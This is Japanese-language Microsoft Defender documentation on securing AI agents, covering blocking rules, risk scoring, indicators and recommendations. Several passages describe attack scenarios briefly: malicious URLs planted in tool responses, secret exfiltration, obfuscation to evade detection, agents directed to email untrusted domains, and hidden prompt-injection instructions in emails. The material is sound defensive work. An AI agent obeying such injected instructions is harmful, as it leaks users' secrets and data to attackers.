- **デフォルトルール**:すべてのエージェントを監査し、アクションをブロックせずにセキュリティアラートを生成します。 これにより、ブロッキングを強制する前に脅威を把握できます。
- **カスタムルール**:一致するアクションを実行前にブロックし、 `BehaviorInfo` テーブルに行動として記録することで、セキュリティチームが脅威を調査し、カスタム検出を構築し、ハンティングクエリを実行し、応答を自動化できるようにします。

Note

Microsoft Prompt Shields for Foundry、Copilot Studio、Microsoft Copilot Agent Builderのブロックイベントも挙動として記録されます。

### リアルタイム保護でサポートされる脅威シナリオ

リアルタイムの保護は、エージェントとの対話に脅威が存在しないかを調査します。 脅威シナリオに対してブロッキングルールを有効にすると、そのシナリオに一致するインタラクションは脅威が検出された介入ポイントでブロックされます。

##### 悪意のあるコンテンツの伝播

悪意のあるコンテンツの伝播は、エージェントが悪意があると特定されたコンテンツを受け取ったり生成したり、伝達したりするときに発生します。 例えば、攻撃者はユーザーのリクエストやツールレスポンスに悪意のあるURLを含めることがあり、エージェントはそれをユーザーと共有したり、別のツールに渡したりします。

**ブロックが有効な場合:** 検出された悪意のあるコンテンツを含むインタラクションはブロックされます。 検出が発生する場所によっては、これが原因で、ユーザー要求がモデルに到達できない、モデルからの応答が配信されない、ツールからのリクエストが実行されない、またはツールからの応答がモデルに返されなくなります。

##### 秘密情報の流出

シークレット流出は、エージェントとの対話でシークレット (API キー、資格情報、アクセス トークンなど) が漏えいしたり、シークレットの転送が施行されたりした場合に発生します。 例えば、エージェントは接続されたデータソースからシークレットを取得し、レスポンスに含めたり、ツールに引数として渡したりします。

**ブロックが有効な場合:** 機密情報の流出と識別されたインタラクションはブロックされます。 これにより、漏出試みを含むユーザー要求を停止したり、モデル応答が秘密を開示するのを阻止したり、秘密を送信するツール呼び出しを停止したり、検出された秘密情報漏出を含むツール応答がモデルに到達するのを防ぐことができます。

##### 回避手法

回避技術は、悪意のある指示やコンテンツを隠してセキュリティ制御を回避しようとします。 例えば、攻撃者は意図を検出しにくくするためにコンテンツをエンコードまたは難読化することがあります。

**ブロックが有効な場合:** 検出された回避手法を含む相互作用はブロックされます。 保護はユーザーリクエスト、モデル応答、ツールリクエスト、ツール応答に適用され、検出されたコンテンツがインタラクションを通過するのを防ぎます。

##### 安全でないメール ドメイン

安全でないメール ドメインのシナリオは、エージェントが、安全ではないか信頼できないと特定されたドメインの受信者に対してメール送信を試行した場合に発生します。 例えば、攻撃者がエージェントに情報を信頼できないドメインのメールアドレスに送信するよう指示することがあります。

**ブロックが有効になっている場合:** 安全でないドメインにメールを送信したと識別されたツール呼び出しは、ツールが実行される前にブロックされます。 このシナリオはツールリクエスト介入点でのみ評価されます。 ユーザーリクエスト、モデルレスポンス、ツールレスポンスにメールアドレスが表示されただけでは、このシナリオではブロックがトリガーされません。

### リアルタイム保護規則を構成する

ルールを表示および管理するには、「**設定**&gt;**AI のセキュリティ**&gt;**ポリシーとルール**&gt;**リアルタイム保護**」に移動します。 組み込みの **既定** のルールは、すべてのエージェントを監査します。 特定の検出の種類をブロックし、特定のエージェントにスコープを設定するカスタム ルールを作成できます。

[Image: Microsoft Defender ポータルのリアルタイム保護ページのスクリーンショットで、ステータス、タイプ、アクション、スコープ列を含むルール一覧が表示されます。]

#### リアルタイム保護規則を作成する

ブロックルールを作成するには:

1. [Microsoft Defender ポータル](https://security.microsoft.com)にサインインします。
2. **設定**&gt;**AI 向けセキュリティ**&gt;**ポリシーと規則**&gt;**リアルタイム保護**に移動します。
3. **[ルールの作成]** を選択します。
4. [ **ルールの詳細** ] ステップで、ルール **の状態**を設定し、 **ルール名** と **ルールの説明**を入力して、[ **次へ**] を選択します。

    [Image: ステータストグル、ルール名、ルール説明フィールドを含む「ルール作成ウィザードルール詳細」ステップのスクリーンショット。]
5. ルールのスコープと検出の種類を構成します。

    - **スコープ**: ルールが **すべての** エージェントに適用されるか特定のエージェントに適用されるかを選択します。
    - **除外**: 特定のエージェントをルールから除外するには、除外するエージェントを選択します。 プラットフォームと公開状態で一覧を絞り込めます。 Microsoft Entra エージェント ID を持つエージェントのみが一覧に表示されます。

        [Image: プラットフォームフィルターと Entra エージェント ID を持つエージェントの一覧を含む「除外するエージェントの選択」ペインのスクリーンショット。]
    - **検出タイプ**: ルールが適用される脅威シナリオを選択し、[**適用**] を選択します。

        [Image: 検出タイプドロップダウンのスクリーンショットで、秘密の流出、悪意のあるコンテンツの拡散、回避手法、および安全でないメールドメインが表示されます。]
6. **次へ**を選択します。
7. ルール名、説明、アクション、スコープ、検出ルール、状態を確認し、[ **作成**] を選択します。

    ルール名、説明、アクション、スコープ、検出ルール、およびステータスを要約した「レビュー&作成」ステップのスクリーンショット。

#### 既存のルールを管理する

[ **リアルタイム保護** ] ページで、ルールを選択して詳細ウィンドウを開きます。ここで、ルールの構成を確認し、[ **ルールの編集]** を選択して変更できます。 ルールを管理するには、ツール バーの **[有効]**、[ **無効]**、および **[削除** ] を使用します。

[Image: リアルタイム保護ページのスクリーンショットで、ルールが選択されており、アクション、範囲、および検出ルールが表示される詳細ペイン。]

### アラート内のプロンプト証拠を管理する

既定では、Microsoft Defenderには、各アラートの証拠として、ユーザーとエージェントの間で交換されるプロンプト スニペットが含まれます。

Note

ローカルの Windows エージェントの場合、デバイスレベルの設定により、AI エージェントのランタイム保護が設定されている場合のプロンプト証拠の収集を有効または無効にします。 「 [プロンプト証拠コレクションの設定](https://learn.microsoft.com/ja-jp/defender-endpoint/configure-ai-agent-runtime-protection#configure-prompt-evidence-collection)」を参照してください。

この設定を構成するには、[ **Settings**&gt;**Security for AI**&gt;**Prompt evidence collection**] に移動し、[ **有効]** をオンまたはオフに切り替えます。

有効にすると、スニペットには、疑わしいと識別され、セキュリティ分類に関連するユーザー プロンプトまたはエージェントの応答の一部のみが含まれます。 機密データとシークレットは編集されます。ただし、顧客の会話は本質的に機密性が高い可能性があります。 証拠は、Defender ポータルで各アラートの一部として使用できます。

[Image: Prompt evidence コレクションページのスクリーンショット(有効化トグル)と、プロンプトスニペットがアラートに表示される仕組みの説明。]
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/security-for-ai/ai-agent-risk-assessment"} -->
## Microsoft DefenderにおけるAIエージェントのリスクを理解する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/ai-agent-risk-assessment
- Summary: Microsoft Defender における AI エージェントのリスク、エクスポージャー、影響範囲、およびセキュリティ推奨事項をどのように解釈し、セキュリティレビューの優先順位をつけるかを学びましょう。

Microsoft Defender における AI エージェントリスクは、セキュリティ管理者が調査やセキュリティ改善のためにエージェントの優先順位をつけるのに役立ちます。 全体的なリスクに加え、実行時のリスク、公開状態、影響範囲をレビューし、エージェントに関連するセキュリティ条件を理解しましょう。

インベントリには、Microsoft Agent 365に登録されたクラウドエージェントと、エンドポイントデバイス上で検出されたローカルエージェントが含まれます。 ディスカバリーは、エージェントに対してすべてのリスク次元がサポートされているという意味ではありません。 動的エージェントリスクはプレビュー中です。 Microsoft Entra ID 保護 におけるライセンスおよび役割については、「[Microsoft Entra ID 保護 におけるリスクの高いエージェント](https://learn.microsoft.com/ja-jp/entra/id-protection/concept-risky-agents)」を参照してください。

Defender のオンボーディングと権限については、「[Microsoft Defender を使用した AI エージェントのセキュリティを有効にする](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/get-started-defender-security-for-ai)」を参照してください。

### エージェントインベントリリスクビュー

**AI Agents** のインベントリには、エージェントとそのリスク情報のリストが提供されており、エージェントを比較し、調査の優先順位をつけることができます。 **クラウド エージェント** タブの **「動的エージェント リスク」** 列には、各エージェントの全体的なリスク レベルが表示されます。 この列を並べ替えて、高リスクのエージェントが先に表示されるようにしてください。

**動的エージェントリスク**、**実行レベル**、**露出レベル**、**爆破半径レベル**フィルターはリストの焦点を絞るのに役立ちます。 **推奨事項**、**曝露の指標**、**影響範囲の指標**の各列には、各エージェントに関する追加情報が記載されています。

[Image: クラウドエージェントのインベントリのスクリーンショットで、全体的なリスク、露出度、爆風範囲、およびセキュリティ指標を示しています。]

このスクリーンショットのエージェント名、識別子、および集計値は一例です。

アクションを選択する前に、エージェントの利用可能なリスクディメンションとサポート指標を確認してください。 ナビゲーションおよび調査手順については、「 [AI エージェントのリスクとセキュリティの状況をレビュー](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/ai-agent-inventory#review-ai-agent-risk-and-security-posture)する」を参照してください。

### 総合的なエージェント リスク

動的エージェント リスクは、Microsoft Defender、Microsoft Purview、およびMicrosoft Entra IDからのシグナルを使用してエージェントの露出、ブラスト半径、ランタイム アクティビティを継続的に評価し、それらを 1 つの全体的なリスク レベルに結合します。 このレポートは、Microsoft Entra 管理センター、Microsoft Defender、Microsoft Purview、および Microsoft Agent 365 で表示できます。 各ディメンションは、エージェントのリスクに関する異なる質問に回答します。

| Dimension | 評価内容 |
| --- | --- |
| 露出リスク | エージェントの構成、認証要件、指示、ガードレールに基づいて、エージェントがどの程度攻撃を受けやすいか。 結果は露出インジケーターとして表示され、それぞれに修正方法に関する推奨事項が示されます。 |
| ブラスト半径 | アクセスできる ID、ツール、データ、接続されたシステム、エージェント、およびローカル エージェントに対して実行されるデバイスに基づいて、エージェントが侵害された場合の潜在的な影響。 |
| ランタイム リスク | エージェントのアクティビティに関連付けられているセキュリティ アラートと検出。 |

家を考えてみてください。 危険にさらされるリスクとは、鍵のかかっていないドアのようなものです。 影響範囲は内側にあるものです。 稼働中のリスクとは、誰かが実際に侵入を試みることです。

サポートされているエージェントの種類の場合、動的エージェント リスクでは、これらの 3 つのディメンションが、低、中、または高の全体的なレベルに結合されます。

エクスポージャー リスクは、エージェントの構成 (使用できるユーザー、認証が必要かどうか、どの程度自律的に動作するかなど) を調べます。 構成条件が確認されると、リスク レベルの説明に役立つエクスポージャ インジケーターになります。 たとえば、トリガーで実行され、その代わりに意思決定を行うツールを使用するエージェントは、高い自律性を持つ実行としてフラグが設定されます。 各インジケーターは、その状態の固有のリスクによって重み付けされ、インジケーターは開始点に加算されるため、1 つのインジケーターでレベルが設定されません。

また、Exposure によって、影響の大きいアクションに対する人間の承認を追加するなど、推奨事項も生成されます。 各レコメンデーションには独自のレベルがあり、それが対処するインジケーターにアタッチされ、それらの条件が危険なパターンに結合されると重みが追加されます。 インジケーターを修正すると、その全体の貢献が削除されますが、組み合わせの別の部分のみを修正すると、余分な重みが削除されます。

Blast radius は、エージェントの ID、ツール、データ、リソース、接続されたエージェントなど、エージェントが侵害された場合に攻撃者が到達する可能性のあるものをマップし、ローカル エージェントの場合は、エージェントが実行されているデバイスをマップします。 また、Microsoft Defender for Endpoint が重大と識別したデバイス上で実行されているエージェントなどのインジケーターも使用します。

ランタイム リスクは、3 つの製品全体からのアラートと検出に基づいて、悪意のある可能性のあるアクティビティを反映します。 これは、エクスポージャー評価によって特定された弱点の悪用の可能性を示す証拠を提供します。これにより、調査に自信と緊急性が追加されます。 また、構成情報だけでは把握できない曝露の量や影響範囲も明らかにできるため、実行時のデータがこれらの指標に反映されます。

アラートは、エージェントが既に持っている弱点と一致すると、より重みを持ちます。 同じアラートの繰り返しはスタックせず、信頼性が高いことが証明された検出はより重みを持ちます。 その後、影響範囲によって潜在的な影響が決まります。 リスクシグナルは調査に優先順位を付けるのに役立ちます。これらは侵害の決定的な証拠ではありません。

リスクは、そのライフサイクルを通じてエージェントに伴います。 エージェントが作成されると、動的エージェント リスクは、その構成とアクセスを評価して、エクスポージャー リスクとブラスト半径を特定し、エージェントが変化するたびにそれらを再計算します。 構成とアクセスの変更は、1 日に数回検出されます。 新しく作成されたエージェントは引き続き評価中であり、すべてのレポートにまだ表示されない場合があります。

エージェントがアクティブになったら、Microsoft Defender、Microsoft Purview、Microsoft Entra ID 保護 は、サポートされている場合、ランタイム リスクについてエージェントを監視します。 全体的なリスクが変化すると、有効になっているリスクベースの条件付きアクセス ポリシーによって新しいレベルが評価され、しきい値に達したエージェントをブロックできます。 全体的なリスクが高くなるには、中または高のランタイム リスク、または管理者による侵害の確認が必要です。 露出とブラスト半径だけでエージェントが中程度に制限されるため、誰かが攻撃する前に危険なセットアップを修正し、高リスクをターゲットとするポリシーによってこれらのエージェントがブロックされないようにすることができます。

リスクの高いエージェントから始めて、優先順位に従ってエージェントを確認します。 Microsoft Defender、Microsoft Entra、Microsoft Purview、Microsoft Agent 365 には、サポートされているエージェントの種類に対して使用可能なリスク ディメンションが表示されるため、作業するポータルから開始できます。

実行時リスクでは、Microsoft Defender XDRまたはMicrosoft Entra ID 保護での調査が必要です。 曝露リスクがある場合は、所有者と共に、担当者の推奨事項について検討する必要があります。 影響範囲を抑えるには、エージェントが必要としないアクセス、ツール、接続を削除する必要があります。 Microsoft Entra 管理センターでは、管理者は侵害を確認したり、エージェントを無効にしたり、リスクを無視したり、エージェントが安全であることを確認することができます。

時間の経過とともに、リスクに対するアラートの影響は薄れていき、解決されたアラートは、分類方法に応じて、未解決のアラートよりもより早く薄れていきます。 何も新しく起こらなければ、エージェントはその設定と到達範囲に見合ったレベルに落ち着きます。 数週間前のアラートでは、エージェントを無期限に高リスクに保つことはありません。 その背後にある弱点が残っている場合は、露出リスクによってエージェントがレビュー リストに保持され、アクティビティが戻った場合は、数分以内にレベルが再び上昇します。

動的エージェント リスク評価は、次に対してサポートされます。

| **エージェントの種類** | **評価されるリスク** |
| --- | --- |
| 独自の ID で動作するエージェント (例: Microsoft Foundry または Copilot Studio で構築されたエージェント) | ✅ 全体的なリスク ✅ 露出リスク ✅ ランタイム リスク ✅ 影響範囲 |
| Windows デバイスで実行されているローカル エージェント | エージェントの各インスタンスについて: ✅ 全体的なリスク ✅ 露出リスク ✅ ランタイム リスク ✅ 影響範囲 |
| ユーザーに代わって動作するエージェント (たとえば、Microsoft 365 Copilot で Agent Builder を使用して構築されたエージェント、SharePoint エージェント、Microsoft 365 Agents Toolkit で構築されたエージェント) | ❌ 全体的なリスク ✅ 露出リスク ❌ ランタイム リスク ✅ 影響範囲 |
| Microsoft クラウドの外部で実行されているクラウド エージェント | サポートしていません |
| Windows以外のデバイスで実行されているローカル エージェント | ❌ 全体的なリスク ✅ 露出リスク ❌ ランタイム リスク ✅ 影響範囲 |

Microsoft Defender では、**動的エージェント リスク**と、**ランタイム レベル**、**エクスポージャー レベル**、**影響範囲レベル**を併せて確認します。 共有された定義と対象範囲は、『[動的エージェント リスクの仕組み](https://learn.microsoft.com/ja-jp/entra/id-protection/concept-risky-agents#how-dynamic-agent-risk-works)』でもご覧いただけます。

エージェントに関連するすべてのアラートが動的エージェントのリスクに寄与するわけではありません。 リスク体験に示された寄与シグナルを活用し、すべての目に見えるアラートが全体の値を変えると決めつけないでください。

[Image: 「旅行計画アシスタント」のスクリーンショット: 実行時のリスクが「High」、影響範囲が「Medium」、波及範囲が「Low」と表示されている。]

#### ダイナミックエージェントリスクが利用できない場合

全体の **N/A** 値とは、動的エージェントリスクがエージェントには適用されないことを意味します。 露出や爆風半径の値はまだ利用可能な場合があります。 それらの値は別々に確認してください。それらは全体的な動的エージェントのリスクレベルを提供しません。

エージェントの種類別の評価範囲については、Microsoft Entra ID 保護 の「[動的エージェント リスクのしくみ](https://learn.microsoft.com/ja-jp/entra/id-protection/concept-risky-agents#how-dynamic-agent-risk-works)」を参照してください。

利用できないランタイム評価は、リスクを示すシグナルが一切ないサポート対象の評価とは異なります。 **なし**と **N/A** は、リスク レベルと評価状態で説明されているとおり、異なる意味を持ちます。

### 露出レベル

曝露インジケーターは、エージェントの設定、指示、アクセシビリティなどの条件に関する文脈を提供します。 セキュリティに関する推奨事項によって特定された構成上の問題も、セキュリティ上のリスク要因となり得ます。

例えば、「**不十分な指示**」は、エージェントの指示に安全かつ予測可能な動作を確保するための十分なガイダンスが含まれていないことを示します。

高い露出レベルは、エージェントの構成、アクティブなエクスポージャー指標、セキュリティに関する推奨事項を見直す理由となります。 各推奨事項の説明と証拠をもとに、どの構成変更が適切かを判断してください。 曝露だけでは、そのエージェントが侵害されているとは限りません。

### ブラスト半径

エージェントのアクセス許可、ツール、接続されたシステム、アクセス可能なデータは、その影響範囲を把握するための背景情報を提供します。

エージェントがアクセスできるシステムやデータ、そしてその権限が情報を読み取り、レコードを変更し、その他の操作を行うことを許可しているかどうかを確認します。 ローカルエージェントの場合は、デバイスと、エージェントを実行するユーザーのアクセス権および権限も考慮してください。

たとえば、「 **特権ビジネスシステムアクセス」** は、主要なビジネスシステムへの書き込みアクセスを示します。 エージェントが本来の目的のために必要とするアクセスは、侵害の潜在的な影響に依然として関連性を持ち得ます。

Blast radius は、すでに発生した損害ではなく、潜在的な影響を指します。

### ローカル エージェントのリスク

Microsoft Defenderはローカルエージェントを評価する際にデバイスおよびユーザーのコンテキストを考慮します。 ローカル エージェントは、多くの場合、デバイスで広範なアクセス許可を持って実行され、ユーザーのアクセス権と特権を継承して、ユーザーの ID で実行できます。

**ローカルエージェント**インベントリには利用可能なリスクレベルとデバイス関連・ユーザー関連の指標が表示されます。 例えば、インジケーターは高リスクデバイス上で動作しているエージェントやリスクの高いユーザーによって利用されているエージェントを識別できます。

[Image: リスクレベルおよびデバイス関連およびユーザー関連の指標を示すローカルエージェントインベントリのスクリーンショット。]

このスクリーンショットのデバイス名、デバイス識別子、アカウント、ドメイン、および概要数は一例です。

利用可能な指標、証拠、推奨事項はエージェントの種類および利用可能なセキュリティ情報によって異なります。 ディスカバリー要件については、「[Microsoft Defender for Endpoint におけるローカル AI エージェントの発見](https://learn.microsoft.com/ja-jp/defender-endpoint/discover-local-ai-agents)」を参照してください。

### リスクレベルと評価状況

エージェントのリスクレベルは、レビューの優先順位付けに役立ちます。 評価ステータスは、Microsoft Defender がエージェントを評価するのに十分な情報を持っているかどうかの文脈を提供します。

| リスク レベル | Description |
| --- | --- |
| **高** | 調査と軽減のために評価されたリスクに優先順位を付けましょう。 |
| **Medium** | 評価されたリスクを確認し、それに影響する条件に対処しましょう。 |
| **Low** | エージェントの目的やアクセスの文脈で優先度の低いリスクを検討してください。 |
| **なし** | 評価では、その分野に寄与するリスクは認められなかった。 この値はエージェントが安全であることを保証するものではありません。 |
| **N/A** | リスク評価はそのエージェントやディメンションには適用されません。 この値をリスクの欠如と解釈しないでください。 |

これらのフィールド値は、サポートされている各評価における全体的なリスク、ランタイム、曝露、影響範囲に適用されます。 評価の可用性は、エージェントのサポート機能と利用可能なセキュリティ情報に依存します。 詳細については、「 動的エージェントリスクが利用できない場合」を参照してください。

### リスク インジケーター

リスク インジケーターは、エージェントに関連付けられているセキュリティ条件を表します。 露出および爆風半径のインジケーターは、構成、ツール、アクセス、設定、エンドポイントおよびユーザーのコンテキストに基づく場合があります。

インジケーターは必ずしも修正可能なものとは限りません。 エージェントの意図した目的または設計が反映されている場合があります。 例えば、エージェントはその機能を果たすために重要なビジネスシステムへのアクセスを必要とする場合があります。

Note

すべてのリスク インジケーターがすべてのエージェント プラットフォームに適用されるわけではありません。 Microsoft Defenderは、必要なプラットフォームのサポートとデータが使用可能な場合にのみインジケーターを評価します。

インジケーターを使って、露出や影響範囲に関連する条件を理解しましょう。 たとえば具体例や推奨事項の対応表については、[AI エージェントのリスク指標と推奨事項](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/ai-agent-risk-indicators-recommendations)を参照してください。

### セキュリティに関する推奨事項

セキュリティに関する推奨事項では、エージェントの露出を減らしたり、安全でない構成に対処したりできる、実行可能な変更を特定します。 利用可能なアクションについて、 **セキュリティ推奨** タブを確認してください。

推奨事項には、対象となる状態を説明する際に役立つ、関連するリスク指標が表示される場合があります。 例えば、**公開された AI エージェントの詳細な運用手順を設定する** は、**公開エージェント** および **弱い指示** に関連付けられています。

エージェントのリスクレベルや利用可能な推奨事項は異なる問いに答えます。 アクティブなインジケーターが使用可能な推奨事項と一致しない場合、リスクの高いエージェントには推奨事項がない可能性があります。 リスクの低いエージェントは、Microsoft Defenderが対応可能な構成問題を検出した際に推奨を受け取ることがあります。

変更を行う前に、推奨事項の説明、証拠、および是正の指針を確認してください。 例としては、 [AIエージェントのリスク指標と推奨](https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/ai-agent-risk-indicators-recommendations)事項を参照してください。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/security-for-ai/ai-agent-risk-indicators-recommendations"} -->
## Microsoft Defender における AI エージェントリスクインジケーター - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/ai-agent-risk-indicators-recommendations
- Summary: Microsoft Defender で AI エージェントのリスク指標やセキュリティ推奨事項を確認し、裏付けとなる証拠を用いてセキュリティ改善を選択しましょう。

リスクインジケーターは、AIエージェントに関連するセキュリティ条件を示します。 セキュリティ管理者は、Microsoft Defender のインジケーターやセキュリティ推奨事項を活用して、実行可能なセキュリティ改善を特定し優先順位付けできます。

指標の文脈と、推奨事項の説明および証拠を組み合わせて活用してください。 すべてのインジケーターが構成エラーを示すわけではなく、アクティブなインジケーターを持つすべてのエージェントに推奨があるわけでもありません。

### 指標の例

以下の例は、指標が暴露や影響範囲についてどのような背景情報を提供しているかを示しています。 それらは完全なリストではありません。

| インジケーター | 説明 | リスクのコンテキスト |
| --- | --- | --- |
| **弱い指示** | エージェントの指示には、安全で予測可能な動作をするための十分な運用上の指針が欠けています。 指示はその機能やツールを踏まえて確認してください。 | 露出。 |
| **公開済みエージェント** | エージェントは公開されており、使用可能です。 そのアクセシビリティと認証要件は、暴露を検証するための背景情報を提供します。 | 露出。 |
| **特権ビジネスシステムアクセス** | エージェントは主要なビジネスシステムへの書き込みアクセス権を持っています。 そのアクションはビジネスデータを変更したり、ビジネスワークフローをトリガーしたりすることがあります。 | 影響範囲。 |
| **重要なデバイス上で動作** | エージェントは重要と識別されたデバイス上で動作します。 デバイスの重要度は、侵害が発生した場合に生じうる影響を把握するための背景情報を提供します。 | 影響範囲。 |
| **高リスクのデバイス上で実行** | エージェントは高リスクレベルのデバイス上で動作します。 エージェントの曝露を調査する際にはデバイスリスクを確認してください。 | 曝露。 |
| **リスクの高いユーザーによって使用** | エージェントはリスクが高いと特定されたユーザーによって使用されます。 関連するユーザーのリスクは、エージェントを調査するための文脈を提供します。 | エクスポージャー。 |

指標の変更が必要かどうか判断する前に、その裏付けとなる文脈をよく確認してください。 エージェントの意図された用途に必要なアクセスは、侵害の潜在的な影響に影響を与える可能性があります。

Note

Microsoft Defenderは、必要なプラットフォームのサポートとデータが使用可能な場合にのみインジケーターを評価します。 表示されていない指標は、関連する状態が存在しないことを証明するものではありません。

### 推奨事項の詳細と証拠

Microsoft Defenderが特定した状態と利用可能な是正措置を理解するために推奨事項を選択してください。 推奨事項には3つのタブがあります:

- **概要**:説明、重大度、関連するリスク指標、およびそれを裏付ける証拠。
- **是正手順**：是正措置のための指針。
- **公開対象の資産**: この勧告の対象となるエージェント。

**関連証拠**のセクションは、なぜ勧告が適用されるのかを説明するのに役立ちます。 次の例「**特権付きビジネスシステムアクセスを持つ高自律性AIエージェントにヒューマンイン・ザ・ループ制御を使用**」では、特権付きビジネスシステムモデルコンテキストプロトコル (MCP) サーバーを証拠として示しています。

**関連するリスク指標**のセクションでは、その推奨事項に関連するセキュリティ上の状況が示されています。 修復ガイダンスに従う前に、説明文、関連指標、証拠を一緒に確認してください。

[Image: 関連指標と Dynamics 365 Sales MCP サーバーの証拠情報を表示した、ヒューマン イン ザ ループ型推奨事項のスクリーンショット。]

### 推奨例

以下の推奨事項は利用可能なセキュリティ改善点とその関連指標を示しています。 可用性はエージェントプラットフォームと利用可能なセキュリティ情報に依存します。

| Recommendation | 説明 | 関連するリスク指標 |
| --- | --- | --- |
| **間接プロンプト注入にさらされるAIエージェントに対して許可されるMCPツールを制限する** | 信頼できないコンテンツに埋め込まれた指示は、エージェントの行動に影響を与えることがあります。 許可されているMCPツールを制限すると、それらの命令が実行できるアクションが制限されます。 | 間接的なプロンプトインジェクション曝露。 |
| **公開されたAIエージェントの詳細な運用手順を設定する** | 不完全な指示は、公開されたエージェントの期待される行動を不明瞭にすることがあります。 運用ガイダンスを、その意図された能力、知識源、ツールに基づいて定義してください。 | 公開エージェント、指示が不十分。 |
| **高自律性のAIエージェントにおけるデータ流出リスクを低減** | 人間の監視なしに行動するエージェントは、意図しない行動によってデータを露出させる可能性があります。 不正な開示のリスクを減らすために、データアクセス権限や使用ツールを見直してください。 | データ持ち出しリスク：高い自律性 |
| **特権的なビジネスシステムアクセスを持つ高自律性AIエージェントには、ヒューマンインザループ制御を活用します** | 特権アクセスにより、自律型エージェントがレコードを変更したり、ビジネスワークフローをトリガーしたりできます。 重要な操作に対する人間によるレビューは、意図しない変更や不正な活動を減らすのに役立ちます。 | 高い自律性、ビジネス システムへの特権アクセス。 |

[Image: 3つのセキュリティ推奨事項のスクリーンショットで、重大度、関連するリスク指標、露出資産数を含みます。]

より長いリストから3つの提言が示されています。 エージェント名は一例です。選択した推奨事項とそのインジケーターマッピングに変更はありません。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/security-for-ai/defender-security-for-ai"} -->
## Microsoft Defenderを使用して、新たな脅威や脆弱性から AI 資産を保護する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/security-for-ai/defender-security-for-ai
- Summary: ビルドと構成からランタイムまで、Microsoft Defenderがライフサイクル全体で AI ワークロードをセキュリティで保護し、AI セキュリティ リスクを管理する組織をサポートする方法について説明します。

人工知能 (AI) を採用すると、従来のアプリケーションによってもたらされるリスクを超えて、新しいセキュリティの脅威と脆弱性が導入されます。 AI は、AI エージェントとアプリケーション、使用する AI モデル、これらの資産へのプラグイン、生成的な AI プロンプトと応答に対して、新しい攻撃サーフェスを公開します。

Microsoft では、AI の開発と運用のファブリックにセキュリティを組み込むことで、責任を持って AI を構築し、安心して大規模に AI を採用できます。 MICROSOFT の AI セキュリティに対する包括的なアプローチの一環として、Microsoft Defenderは、AI 資産を検出し、開発、構成、実行時に AI 固有の脅威を検出、ブロック、調査するのに役立ちます。

この記事では、脆弱性や新たな脅威から AI 資産を保護するのに役立つMicrosoft Defender機能の概要について説明します。

AIセキュリティの議論の多くは、プロンプトインジェクションのようにエージェントを直接標的にする攻撃に焦点を当てています。 しかし、攻撃者はエージェントが依存する信頼されたアイデンティティや委任された関係も悪用できます。 Microsoft Defenderは、信頼できるエージェントワークフローを武器化するために使われうるエージェント実行パスとアイデンティティパスの両方を保護するのに役立ちます。

### AI の脅威の状況

AI セキュリティの脅威は、ビルド時や構成上のリスク (構成ミスや安全でない依存関係など) から、AI エージェントやアプリケーションに影響を与えるランタイムの脅威まで、AI ライフサイクル全体に及びます。

AI 資産に対する主なセキュリティ リスクは次のとおりです。

- **モデルおよびサプライチェーンリスク** - AI資産が依存するモデルは価値の高い標的です。 モデルのサプライ チェーンで 1 つの依存関係が侵害されると、それに依存するすべてのエージェントとアプリケーションを、資格情報の流出、バックドアのインストール、インフラストラクチャ全体への脆弱性の分散のための攻撃ベクトルに変えることができます。
- **エージェントの誤設定と過剰権限** - 過剰な権限を持つエージェントや、不適切に設定されたツール認証は、センシティブリソースへの不正アクセスを可能にすることがあります。
- **ランタイムの乱用と誤用** - エージェントやアプリケーションは、悪意ある入力、予期せぬ推論経路、または依存関係の侵害により実行時に安全でない動作を実行できることがあります。
- **プロンプト型およびコンテンツ型攻撃** - 悪意ある入力に加え、メールや取得したコンテンツに埋め込まれた隠し指示を用いたゼロクリック攻撃のような、より巧妙な手法はエージェントの行動を操作したり、データ漏洩を引き起こしたり、意図しない行動を引き起こしたりすることがあります。
- **信頼されたアイデンティティの侵害と委任された悪用** - 攻撃者はユーザーのIDを侵害し、委任された権限を悪用して信頼されたエージェントのワークフローを駆動し、正当に見える悪意ある行為を引き起こす可能性があります。

これらのリスクに対処するには、検出、ポスチャ管理、検出、ランタイム保護にまたがるセキュリティ制御が必要です。

### Microsoft Defenderを使用して AI ライフサイクル全体で AI 資産をセキュリティで保護する

Microsoft Defenderは、AI 資産の可視性を提供し、セキュリティ体制を評価し、AI 固有の脅威を検出してブロックし、脅威を調査するために必要なシグナルとコンテキストを提供することで、AI ライフサイクル全体で AI リスクに対処するのに役立ちます。これには、ビルド時間から AI アプリケーションやエージェントのライフサイクル (ランタイムを含む) が含まれます。

[Image: AIライフサイクルリスクの図で、使用状況、エージェントの不適切な動作、データ漏洩、モデル上の脅威を強調。]

以下のセクションでは、Microsoft Defender がこれらの機能をどのように適用するかについて説明します:

- **AIエージェント**では、ツールの使用やエージェントの意思決定を含む構成、権限、実行時の挙動がリスクをもたらします。
- モデル、プラットフォーム、サービス、統合を含む**AIアプリケーションやインフラ**では、サプライチェーンのリスク、構成、導入の弱点がより広範な攻撃経路を生み出します。

### Microsoft Defenderを使用して AI エージェントを保護する

AI エージェントは、接続されたシステムに対して推論、ツールの呼び出し、データへのアクセス、自律的なアクションを実行する能力により、固有のセキュリティ リスクを導入します。 大規模なエージェントをセキュリティで保護するには、攻撃の根本原因を検出するために、一元的な可視性、セキュリティ体制とリスク管理、ランタイム保護、高度な調査機能が必要です。

[Microsoft Agent 365](https://learn.microsoft.com/ja-jp/microsoft-agent-365/overview)は、組織内のAIエージェントを管理・管理するためのエンタープライズコントロールプレーンを提供します。 Agent 365ライセンスを有効にすると、Microsoft DefenderはAgent 365と統合され、[サポート対象エンドポイントのローカルAIエージェント](https://learn.microsoft.com/ja-jp/defender-endpoint/local-agent-discovery-overview)を含むすべてのマネージドエージェントを保護します。 この統合により、ディスカバリー、態勢管理、リアルタイムの保護、調査が提供されます。 脅威検出は、Microsoft Copilot Studio、Microsoft Foundry、Microsoft Copilot Agent Builder、およびMicrosoft Agent 365 SDKを通じて統合されたエージェントからの観察可能性データを使用します。

